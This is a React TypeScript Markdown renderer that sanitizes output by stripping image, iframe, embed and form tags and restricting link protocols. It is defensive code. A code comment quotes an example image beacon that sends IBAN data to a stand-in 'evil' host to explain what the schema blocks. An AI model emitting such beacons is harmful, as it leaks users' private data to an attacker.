import ReactMarkdown from 'react-markdown';
import remarkGfm from 'remark-gfm';
import rehypeRaw from 'rehype-raw';
import rehypeSanitize, { defaultSchema } from 'rehype-sanitize';

interface Props {
    content: string;
    className?: string;
    theme?: 'dark' | 'light';
    allowHtml?: boolean;
}

const SAFE_LINK_PROTOCOL_RE = /^(?:https?:\/\/|mailto:|\/|#)/i;

// Strict sanitize schema: removes <img>, <iframe>, <object>, <embed>, <form> completely
// to block Markdown image PII exfiltration beacons (e.g. ![](https://evil/?d=[IBAN_1]))
const STRICT_MARKDOWN_SCHEMA = {
    ...defaultSchema,
    tagNames: (defaultSchema.tagNames ?? []).filter(
        tag => !['img', 'picture', 'source', 'iframe', 'object', 'embed', 'form'].includes(tag)
    ),
    protocols: {
        ...defaultSchema.protocols,
        href: ['http', 'https', 'mailto'],
    },
};

export function MarkdownRenderer({
    content,
    className = '',
    theme = 'dark',
    allowHtml = false,
}: Props) {
    if (!content) return null;

    const sanitizePlugin: [typeof rehypeSanitize, typeof STRICT_MARKDOWN_SCHEMA] = [
        rehypeSanitize,
        STRICT_MARKDOWN_SCHEMA,
    ];
    const rehypePlugins = allowHtml ? [rehypeRaw, sanitizePlugin] : [sanitizePlugin];

    return (
        <div
            className={`markdown-renderer ${theme === 'light' ? 'markdown-renderer--light' : ''} ${className}`.trim()}
        >
            <ReactMarkdown
                remarkPlugins={[remarkGfm]}
                rehypePlugins={rehypePlugins}
                components={{
                    img: () => null,
                    table: ({ children, ...rest }) => (
                        <div className="markdown-table-scroll">
                            <table {...rest}>{children}</table>
                        </div>
                    ),
                    a: ({ href, children, ...rest }) => {
                        const safeHref =
                            href && SAFE_LINK_PROTOCOL_RE.test(href.trim()) ? href.trim() : undefined;
                        if (!safeHref) {
                            return <span>{children}</span>;
                        }
                        return (
                            <a href={safeHref} target="_blank" rel="noopener noreferrer" {...rest}>
                                {children}
                            </a>
                        );
                    },
                }}
            >
                {content}
            </ReactMarkdown>
        </div>
    );
}
